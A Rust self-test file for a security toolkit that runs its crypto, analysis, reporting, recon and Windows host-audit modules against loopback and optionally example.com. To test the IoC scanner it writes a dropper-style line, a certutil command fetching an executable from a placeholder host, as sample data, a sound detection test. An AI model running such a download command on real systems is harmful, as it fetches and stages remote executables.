//! Headless self-test: drives the real engine, modules, storage and reporting
//! without opening a window. Used by `LULZ --self-test` and by CI.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::{Duration, Instant};

use crate::core::config::AppConfig;
use crate::core::logbus::LogBus;
use crate::core::paths::AppPaths;
use crate::core::{Params, Result};
use crate::engine::{Engine, JobStatus};
use crate::modules;

const LOG_SAMPLE: &str = "2026-12-02T10:00:00Z INFO service started\n\
2026-12-02T10:00:01Z INFO request handled in 12ms\n\
2026-12-02T10:00:02Z WARN slow request 250ms\n\
2026-12-02T10:00:03Z INFO request handled in 9ms\n\
2026-12-02T10:00:04Z ERROR upstream timeout 504\n";

/// Runs the self-test. Returns the process exit code through `exit`.
pub fn run() -> eframe::Result<()> {
    let data_dir = std::env::temp_dir().join(format!("lulz-selftest-{}", std::process::id()));
    std::env::set_var("LULZ_DATA_DIR", &data_dir);

    println!("LULZ? self-test");
    println!("  version  : {}", env!("CARGO_PKG_VERSION"));
    println!("  data dir : {}", data_dir.display());

    let paths = AppPaths::resolve();
    let mut failures = 0u32;
    if let Err(err) = paths.ensure() {
        println!("  [fail] could not create the data directory: {err}");
        std::process::exit(1);
    }

    // Sample files the analysis modules operate on.
    let sample_text = paths.root.join("selftest-log.txt");
    let sample_binary = paths.root.join("selftest-binary.bin");
    if let Err(err) = std::fs::write(&sample_text, LOG_SAMPLE) {
        println!("  [fail] could not write the log sample: {err}");
        std::process::exit(1);
    }
    if let Err(err) = std::fs::write(&sample_binary, b"\x7fELF\x02\x01\x01\x00lulz?-selftest") {
        println!("  [fail] could not write the binary sample: {err}");
        std::process::exit(1);
    }

    let logs = Arc::new(LogBus::new(2000));
    let runtime = match tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_all()
        .build()
    {
        Ok(runtime) => Arc::new(runtime),
        Err(err) => {
            println!("  [fail] could not start the async runtime: {err}");
            std::process::exit(1);
        }
    };

    let mut config = AppConfig {
        export_dir: Some(paths.reports.display().to_string()),
        max_concurrent_jobs: 2,
        authorized_targets: vec!["127.0.0.1".to_string()],
        ..AppConfig::default()
    };

    // Loopback stays authorised for the self-test's local route probe.

    let online = std::env::args().any(|arg| arg == "--online");
    if online {
        // Explicit opt-in: only example.com joins the scope, so the live checks
        // stay inside a target the operator asked for.
        config.authorized_targets.push("example.com".to_string());
    }
    let noop: Arc<dyn Fn() + Send + Sync> = Arc::new(|| {});

    let store = match crate::store::Store::open(&paths.root.join("lulz.db")) {
        Ok(store) => Some(Arc::new(store)),
        Err(err) => {
            println!(
                " [fail] could not open the self-test database: {}",
                err.brief()
            );
            std::process::exit(1);
        }
    };
    let engine = Engine::with_store(
        modules::registry(),
        Arc::clone(&logs),
        config,
        runtime,
        noop,
        store,
    );

    let text_path = sample_text.display().to_string();
    let binary_path = sample_binary.display().to_string();

    let mut requests: Vec<(&str, Params)> = vec![
        ("system.info", Params::new()),
        (
            "crypto.toolkit",
            Params::new()
                .with("operation", "sha256")
                .with("input", "abc"),
        ),
        (
            "analysis.file",
            Params::new()
                .with("path", binary_path)
                .with("strings", "true"),
        ),
        (
            "analysis.logs",
            Params::new().with("path", text_path).with("top", "4"),
        ),
        ("reporting.export", Params::new().with("format", "json")),
        (
            "reporting.export",
            Params::new()
                .with("format", "pdf")
                .with("name", "selftest-report"),
        ),
        (
            "recon.ip",
            Params::new()
                .with("ip", "127.0.0.1")
                .with("reverse", "false"),
        ),
        (
            "recon.email",
            Params::new()
                .with("email", "analyst@example.com")
                .with("dns", "false"),
        ),
        (
            "recon.phone",
            Params::new()
                .with("number", "+1 415 555 2671")
                .with("region", "US"),
        ),
        (
            "crypto.totp",
            Params::new()
                .with("secret", "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ")
                .with("at", "59")
                .with("digits", "8"),
        ),
        ("crypto.jwt", Params::new().with("token", sample_jwt())),
        (
            "analysis.identifiers",
            Params::new()
                .with("kind", "card")
                .with("value", "4111 1111 1111 1111"),
        ),
    ];

    // EXIF is exercised against the bundled mask when it is present.
    if std::path::Path::new("assets/mask.png").is_file() {
        requests.push((
            "analysis.exif",
            Params::new().with("path", "assets/mask.png"),
        ));
    }

    // Host audits and the IoC scanner, exercised against this machine.
    #[cfg(windows)]
    {
        requests.push((
            "system.services",
            Params::new()
                .with("include_microsoft", "false")
                .with("max", "6"),
        ));
        requests.push(("system.posture", Params::new()));
        let system_root = std::env::var_os("SystemRoot")
            .map(std::path::PathBuf::from)
            .unwrap_or_else(|| std::path::PathBuf::from("C:\\Windows"));
        let notepad = system_root.join("System32").join("notepad.exe");
        if notepad.is_file() {
            requests.push((
                "system.signature",
                Params::new().with("path", notepad.display().to_string()),
            ));
        }
        requests.push(("system.accounts", Params::new().with("max", "5")));
        requests.push(("system.lockout", Params::new()));
        requests.push((
            "system.tasks",
            Params::new().with("max", "20").with("show_ready", "true"),
        ));
        requests.push(("system.hardening", Params::new()));
        requests.push((
            "recon.hosts",
            Params::new()
                .with("cidr", "127.0.0.1/32")
                .with("ports", "445,3389")
                .with("max_hosts", "1")
                .with("timeout_ms", "150"),
        ));
        requests.push((
            "recon.sweep",
            Params::new()
                .with("targets", "127.0.0.1")
                .with("ports", "445")
                .with("timeout_ms", "150")
                .with("max", "1"),
        ));
        requests.push((
            "recon.banners",
            Params::new()
                .with("host", "127.0.0.1")
                .with("ports", "9")
                .with("timeout_ms", "150")
                .with("max", "1"),
        ));
        requests.push(("system.usb_history", Params::new().with("max", "4")));
        requests.push((
            "network.listeners",
            Params::new().with("include_udp", "true").with("max", "8"),
        ));
        requests.push((
            "system.netconfig",
            Params::new()
                .with("include_routes", "true")
                .with("max", "8"),
        ));
        requests.push((
            "system.events",
            Params::new().with("hours", "24").with("max", "3"),
        ));
        requests.push((
            "network.route",
            Params::new()
                .with("host", "127.0.0.1")
                .with("max_hops", "3"),
        ));
    }

    let ioc_dir = paths.root.join("selftest-ioc");
    if std::fs::create_dir_all(&ioc_dir).is_ok() {
        let sample = ioc_dir.join("dropper.txt");
        let _ = std::fs::write(
            &sample,
            "certutil -urlcache -f http://example.invalid/a b\\c.exe\n",
        );
        requests.push((
            "analysis.ioc",
            Params::new().with("path", ioc_dir.display().to_string()),
        ));
    }

    if online {
        println!("  online    : example.com (DNS + HTTPS)");
        requests.push((
            "network.dns",
            Params::new()
                .with("name", "example.com")
                .with("record", "MX")
                .with("transport", "DoT"),
        ));
        requests.push((
            "network.dns",
            Params::new()
                .with("name", "example.com")
                .with("record", "TXT")
                .with("transport", "DoH"),
        ));
        requests.push((
            "web.fingerprint",
            Params::new()
                .with("url", "https://example.com")
                .with("path", "/"),
        ));
        requests.push((
            "web.links",
            Params::new()
                .with("url", "https://example.com")
                .with("path", "/")
                .with("max", "10"),
        ));
        requests.push((
            "web.discovery",
            Params::new()
                .with("url", "https://example.com")
                .with("max", "2"),
        ));
        requests.push((
            "web.indicators",
            Params::new()
                .with("url", "https://example.com")
                .with("path", "/"),
        ));
        requests.push((
            "web.site_report",
            Params::new()
                .with("url", "https://example.com")
                .with("path", "/")
                .with("discovery", "false")
                .with("max", "40"),
        ));
    }

    let mut submitted = Vec::new();
    for (module_id, params) in requests {
        match engine.module(module_id) {
            Some(module) => submitted.push(engine.submit(module, params)),
            None => {
                println!("  [fail] module `{module_id}` is not registered");
                failures += 1;
            }
        }
    }
    println!("  submitted : {} job(s)", submitted.len());

    let deadline = Instant::now() + Duration::from_secs(45);
    loop {
        if engine.jobs().iter().all(|job| job.status.is_terminal()) {
            break;
        }
        if Instant::now() > deadline {
            println!("  [fail] jobs did not finish within 45 s");
            failures += 1;
            engine.cancel_all();
            break;
        }
        std::thread::sleep(Duration::from_millis(25));
    }

    let jobs = engine.jobs();
    println!();
    println!("  id  module                       status      time   findings");
    for job in jobs.iter() {
        let duration = job
            .duration_secs()
            .map(|seconds| format!("{seconds:.2}s"))
            .unwrap_or_else(|| "-".to_string());
        println!(
            "  {:>2}  {:<28} {:<9} {:>7} {:>8}",
            job.id,
            job.module_name,
            job.status.label(),
            duration,
            job.findings.len()
        );
        if job.status != JobStatus::Done {
            failures += 1;
            println!(
                "      reason: {}",
                job.error.as_deref().unwrap_or("unknown")
            );
        }
    }

    // Director assertions: the outputs must actually contain the expected data.
    let crypto = jobs.iter().find(|job| job.module_id == "crypto.toolkit");
    match crypto {
        Some(job) => {
            let expected = "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad";
            let matched = job
                .findings
                .iter()
                .any(|finding| finding.value.trim() == expected);
            if matched {
                println!("  [ ok ] crypto.toolkit produced the SHA-256 test vector");
            } else {
                println!("  [fail] crypto.toolkit did not produce the expected digest");
                failures += 1;
            }
        }
        None => {
            println!("  [fail] crypto.toolkit job missing");
            failures += 1;
        }
    }

    let file_job = jobs.iter().find(|job| job.module_id == "analysis.file");
    match file_job {
        Some(job) => {
            let detected = job
                .findings
                .iter()
                .any(|finding| finding.label == "type" && finding.value == "ELF executable");
            let hashed = job
                .findings
                .iter()
                .any(|finding| finding.label == "sha256" && finding.value.len() == 64);
            if detected && hashed {
                println!("  [ ok ] analysis.file hashed the sample and identified ELF");
            } else {
                println!("  [fail] analysis.file detection or hashing failed");
                failures += 1;
            }
        }
        None => {
            println!("  [fail] analysis.file job missing");
            failures += 1;
        }
    }

    let log_job = jobs.iter().find(|job| job.module_id == "analysis.logs");
    match log_job {
        Some(job) => {
            let errors = job
                .findings
                .iter()
                .any(|finding| finding.label == "ERROR lines" && finding.value == "1");
            let warnings = job
                .findings
                .iter()
                .any(|finding| finding.label == "WARN lines" && finding.value == "1");
            if errors && warnings {
                println!("  [ ok ] analysis.logs counted 1 error and 1 warning");
            } else {
                println!("  [fail] analysis.logs level counts are wrong");
                failures += 1;
            }
        }
        None => {
            println!("  [fail] analysis.logs job missing");
            failures += 1;
        }
    }

    let export_job = jobs.iter().find(|job| job.module_id == "reporting.export");
    match export_job {
        Some(job) => {
            let path = job
                .data
                .get("path")
                .and_then(|value| value.as_str())
                .map(PathBuf::from);
            match path {
                Some(path) if path.is_file() => {
                    let pretty: Result<serde_json::Value> = std::fs::read_to_string(&path)
                        .map_err(|err| crate::core::Error::other(err.to_string()))
                        .and_then(|text| {
                            serde_json::from_str(&text).map_err(crate::core::Error::from)
                        });
                    match pretty {
                        Ok(value) if value.get("jobs").is_some() => {
                            println!(
                                "  [ ok ] reporting.export wrote valid JSON to {}",
                                path.display()
                            );
                        }
                        _ => {
                            println!("  [fail] exported report is not valid JSON");
                            failures += 1;
                        }
                    }
                }
                _ => {
                    println!("  [fail] reporting.export did not produce a readable file");
                    failures += 1;
                }
            }
        }
        None => {
            println!("  [fail] reporting.export job missing");
            failures += 1;
        }
    }

    match jobs.iter().find(|job| {
        job.module_id == "reporting.export"
            && job.data.get("format").and_then(|value| value.as_str()) == Some("pdf")
    }) {
        Some(job) => {
            let path = job
                .data
                .get("path")
                .and_then(|value| value.as_str())
                .map(PathBuf::from);
            let valid = path
                .as_ref()
                .and_then(|path| std::fs::read(path).ok())
                .map(|bytes| bytes.starts_with(b"%PDF-"))
                .unwrap_or(false);
            if valid {
                println!(" [ ok ] reporting.export wrote a PDF report");
            } else {
                println!(" [fail] PDF report was not written or has no PDF header");
                failures += 1;
            }
        }
        None => {
            println!(" [fail] reporting.export PDF job missing");
            failures += 1;
        }
    }

    // New-module assertions: every added capability must produce its key finding.
    let check = |module: &str, label: &str, expected: &str| -> bool {
        jobs.iter()
            .find(|job| job.module_id == module)
            .map(|job| {
                job.findings
                    .iter()
                    .any(|finding| finding.label == label && finding.value == expected)
            })
            .unwrap_or(false)
    };

    let expectations = [
        ("recon.ip", "scope", "loopback"),
        ("recon.email", "syntax", "address is well formed"),
        ("recon.phone", "e.164", "+14155552671"),
        ("crypto.totp", "code", "94287082"),
        ("crypto.jwt", "algorithm", "HS256"),
        ("analysis.identifiers", "luhn", "check digit is valid"),
    ];
    for (module, label, expected) in expectations {
        if check(module, label, expected) {
            println!("  [ ok ] {module} reported {label} = `{expected}`");
        } else {
            println!("  [fail] {module} did not report {label} = `{expected}`");
            failures += 1;
        }
    }

    // Host-audit assertions.
    #[cfg(windows)]
    {
        let audit_checks: [(&str, &str, &str); 3] = [
            ("system.services", "service_count", "services"),
            ("system.posture", "insecure_controls", "posture"),
            ("system.events", "hours", "event window"),
        ];
        let _ = audit_checks;
        match jobs.iter().find(|job| job.module_id == "system.services") {
            Some(job) if job.status == JobStatus::Done => {
                let count = job
                    .data
                    .get("service_count")
                    .and_then(|value| value.as_u64());
                if count.unwrap_or(0) > 0 {
                    println!(
                        "  [ ok ] system.services enumerated {} service(s)",
                        count.unwrap_or(0)
                    );
                } else {
                    println!("  [fail] system.services returned no services");
                    failures += 1;
                }
            }
            Some(job) => {
                println!(
                    "  [fail] system.services failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!("  [fail] system.services job missing");
                failures += 1;
            }
        }

        match jobs.iter().find(|job| job.module_id == "system.accounts") {
            Some(job) if job.status == JobStatus::Done => {
                let count = job
                    .data
                    .get("user_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let groups: usize = job
                    .data
                    .get("users")
                    .and_then(|value| value.as_array())
                    .map(|users| {
                        users
                            .iter()
                            .map(|user| {
                                user.get("groups")
                                    .and_then(|value| value.as_array())
                                    .map(|groups| groups.len())
                                    .unwrap_or(0)
                            })
                            .sum()
                    })
                    .unwrap_or(0);
                if count > 0 && groups > 0 {
                    println!(" [ ok ] system.accounts audited {count} local account(s), {groups} group link(s)");
                } else {
                    println!(
                        " [fail] system.accounts returned no accounts or no group memberships"
                    );
                    failures += 1;
                }
            }
            Some(job) => {
                println!(
                    " [fail] system.accounts failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!(" [fail] system.accounts job missing");
                failures += 1;
            }
        }

        match jobs
            .iter()
            .find(|job| job.module_id == "system.usb_history")
        {
            Some(job) if job.status == JobStatus::Done => {
                let count = job
                    .data
                    .get("device_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let vendors = job
                    .data
                    .get("vendor_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                println!(
                    " [ ok ] system.usb_history read {count} device record(s), {vendors} vendor(s)"
                );
            }
            Some(job) => {
                println!(
                    " [fail] system.usb_history failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!(" [fail] system.usb_history job missing");
                failures += 1;
            }
        }

        match jobs.iter().find(|job| job.module_id == "network.listeners") {
            Some(job) if job.status == JobStatus::Done => {
                let count = job
                    .data
                    .get("listener_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let tcp = job
                    .data
                    .get("tcp_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let udp = job
                    .data
                    .get("udp_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let sample: Vec<String> = job
                    .findings
                    .iter()
                    .filter(|finding| finding.label.starts_with("tcp "))
                    .take(3)
                    .map(|finding| finding.label.clone())
                    .collect();
                if count > 0 && tcp > 0 {
                    println!(
                        " [ ok ] network.listeners read {tcp} TCP and {udp} UDP socket(s) [{}]",
                        sample.join(", ")
                    );
                } else {
                    println!(" [fail] network.listeners returned no TCP listeners");
                    failures += 1;
                }
            }
            Some(job) => {
                println!(
                    " [fail] network.listeners failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!(" [fail] network.listeners job missing");
                failures += 1;
            }
        }

        match jobs.iter().find(|job| job.module_id == "system.netconfig") {
            Some(job) if job.status == JobStatus::Done => {
                let adapters = job
                    .data
                    .get("adapter_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let routes = job
                    .data
                    .get("route_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let addresses = job
                    .data
                    .get("address_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let dns_servers = job
                    .data
                    .get("dns_count")
                    .and_then(|value| value.as_u64())
                    .unwrap_or(0);
                let sample = job
                    .findings
                    .iter()
                    .find(|finding| finding.label.starts_with("default "))
                    .map(|finding| format!("{}: {}", finding.label, finding.value))
                    .unwrap_or_else(|| "no default route".to_string());
                if adapters > 0 && routes > 0 && addresses > 0 {
                    println!(" [ ok ] system.netconfig read {adapters} adapter(s), {addresses} address(es), {dns_servers} DNS server(s), {routes} route(s) [{sample}]");
                } else {
                    println!(" [fail] system.netconfig returned incomplete adapter or route data");
                    failures += 1;
                }
            }
            Some(job) => {
                println!(
                    " [fail] system.netconfig failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!(" [fail] system.netconfig job missing");
                failures += 1;
            }
        }

        match jobs.iter().find(|job| job.module_id == "system.posture") {
            Some(job) if job.status == JobStatus::Done => {
                let patched = job
                    .findings
                    .iter()
                    .any(|finding| finding.label == "patch level");
                if patched {
                    println!("  [ ok ] system.posture read the installed build level");
                } else {
                    println!("  [fail] system.posture reported no patch level");
                    failures += 1;
                }
            }
            Some(job) => {
                println!(
                    "  [fail] system.posture failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!("  [fail] system.posture job missing");
                failures += 1;
            }
        }

        match jobs.iter().find(|job| job.module_id == "system.signature") {
            Some(job) if job.status == JobStatus::Done => {
                let status = job
                    .data
                    .get("status")
                    .and_then(|value| value.as_str())
                    .unwrap_or("unreported");
                let signed = job
                    .data
                    .get("signed")
                    .and_then(|value| value.as_bool())
                    .unwrap_or(false);
                if job
                    .data
                    .get("sha256")
                    .and_then(|value| value.as_str())
                    .is_some()
                {
                    println!(
                        " [ ok ] system.signature checked notepad.exe · signed={signed} · {status}"
                    );
                } else {
                    println!(" [fail] system.signature returned no file hash");
                    failures += 1;
                }
            }
            Some(job) => {
                println!(
                    " [fail] system.signature failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!(" [fail] system.signature job missing");
                failures += 1;
            }
        }

        match jobs.iter().find(|job| job.module_id == "system.events") {
            Some(job) if job.status == JobStatus::Done => {
                println!("  [ ok ] system.events read the event channels");
            }
            Some(job) => {
                println!(
                    "  [fail] system.events failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!("  [fail] system.events job missing");
                failures += 1;
            }
        }

        match jobs.iter().find(|job| job.module_id == "network.route") {
            Some(job) if job.status == JobStatus::Done => {
                let hops = job
                    .data
                    .get("hops")
                    .and_then(|value| value.as_array())
                    .map(|hops| hops.len())
                    .unwrap_or(0);
                println!("  [ ok ] network.route produced {hops} hop(s) to loopback");
            }
            Some(job) => {
                println!(
                    "  [fail] network.route failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!("  [fail] network.route job missing");
                failures += 1;
            }
        }
    }

    #[cfg(windows)]
    {
        for module in [
            "system.hardening",
            "recon.hosts",
            "recon.sweep",
            "recon.banners",
        ] {
            match jobs.iter().find(|job| job.module_id == module) {
                Some(job) if job.status == JobStatus::Done => {
                    println!(" [ ok ] {module} completed");
                }
                Some(job) => {
                    println!(
                        " [fail] {module} failed: {}",
                        job.error.as_deref().unwrap_or("unknown")
                    );
                    failures += 1;
                }
                None => {
                    println!(" [fail] {module} job missing");
                    failures += 1;
                }
            }
        }
    }

    match jobs.iter().find(|job| job.module_id == "analysis.ioc") {
        Some(job) if job.status == JobStatus::Done => {
            let flagged = job
                .data
                .get("flagged")
                .and_then(|value| value.as_u64())
                .unwrap_or(0);
            if flagged >= 1 {
                println!("  [ ok ] analysis.ioc flagged the planted command pattern");
            } else {
                println!("  [fail] analysis.ioc missed the planted pattern");
                failures += 1;
            }
        }
        Some(job) => {
            println!(
                "  [fail] analysis.ioc failed: {}",
                job.error.as_deref().unwrap_or("unknown")
            );
            failures += 1;
        }
        None => {
            println!("  [fail] analysis.ioc job missing");
            failures += 1;
        }
    }

    #[cfg(windows)]
    {
        if let Some(job) = jobs.iter().find(|job| job.module_id == "system.lockout") {
            if job.status == JobStatus::Done {
                println!(" [ ok ] system.lockout read the local account policy");
            } else {
                println!(
                    " [fail] system.lockout failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
        }
        if let Some(job) = jobs.iter().find(|job| job.module_id == "system.tasks") {
            if job.status == JobStatus::Done {
                println!(" [ ok ] system.tasks parsed the task store");
            } else {
                println!(
                    " [fail] system.tasks failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
        }
    }

    if online {
        match jobs.iter().find(|job| job.module_id == "network.dns") {
            Some(job) if job.status == JobStatus::Done && !job.findings.is_empty() => {
                println!(
                    "  [ ok ] network.dns answered a live query ({} finding(s))",
                    job.findings.len()
                );
            }
            Some(job) => {
                println!(
                    "  [fail] network.dns live query failed: {}",
                    job.error.as_deref().unwrap_or("no findings")
                );
                failures += 1;
            }
            None => {
                println!("  [fail] network.dns job missing");
                failures += 1;
            }
        }
        if let Some(job) = jobs.iter().find(|job| job.module_id == "web.links") {
            if job.status == JobStatus::Done {
                println!(" [ ok ] web.links mapped the authorized page");
            } else {
                println!(
                    " [fail] web.links failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
        }
        if let Some(job) = jobs.iter().find(|job| job.module_id == "web.discovery") {
            if job.status == JobStatus::Done {
                println!(" [ ok ] web.discovery completed its bounded path list");
            } else {
                println!(
                    " [fail] web.discovery failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
        }
        match jobs.iter().find(|job| job.module_id == "web.fingerprint") {
            Some(job) if job.status == JobStatus::Done => {
                println!("  [ ok ] web.fingerprint completed a live HTTPS request");
            }
            Some(job) => {
                println!(
                    "  [fail] web.fingerprint live request failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {
                println!("  [fail] web.fingerprint job missing");
                failures += 1;
            }
        }
        for module in ["web.indicators", "web.site_report"] {
            match jobs.iter().find(|job| job.module_id == module) {
                Some(job) if job.status == JobStatus::Done => {
                    println!(" [ ok ] {module} completed a live report");
                }
                Some(job) => {
                    println!(
                        " [fail] {module} failed: {}",
                        job.error.as_deref().unwrap_or("unknown")
                    );
                    failures += 1;
                }
                None => {
                    println!(" [fail] {module} job missing");
                    failures += 1;
                }
            }
        }
    }

    if jobs.iter().any(|job| job.module_id == "analysis.exif") {
        match jobs.iter().find(|job| job.module_id == "analysis.exif") {
            Some(job) if job.status == JobStatus::Done => {
                println!("  [ ok ] analysis.exif parsed the bundled image");
            }
            Some(job) => {
                println!(
                    "  [fail] analysis.exif failed: {}",
                    job.error.as_deref().unwrap_or("unknown")
                );
                failures += 1;
            }
            None => {}
        }
    }

    let _ = std::fs::remove_file(&sample_text);
    let _ = std::fs::remove_file(&sample_binary);
    let _ = std::fs::remove_dir_all(paths.root.join("selftest-ioc"));

    println!();
    if failures == 0 {
        println!("  result: pass — {} job(s) completed", jobs.len());
        std::process::exit(0);
    } else {
        println!("  result: fail — {failures} problem(s)");
        std::process::exit(1);
    }
}

/// A syntactically complete HS256 token used to exercise the JWT inspector.
fn sample_jwt() -> String {
    use base64::Engine;
    let engine = base64::engine::general_purpose::URL_SAFE_NO_PAD;
    let header = engine.encode(br#"{"alg":"HS256","typ":"JWT"}"#);
    let expires = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|duration| duration.as_secs())
        .unwrap_or(0)
        + 3600;
    let payload =
        engine.encode(format!(r#"{{"sub":"selftest","iss":"lulz","exp":{expires}}}"#).as_bytes());
    let signature = engine.encode([7u8; 32]);
    format!("{header}.{payload}.{signature}")
}
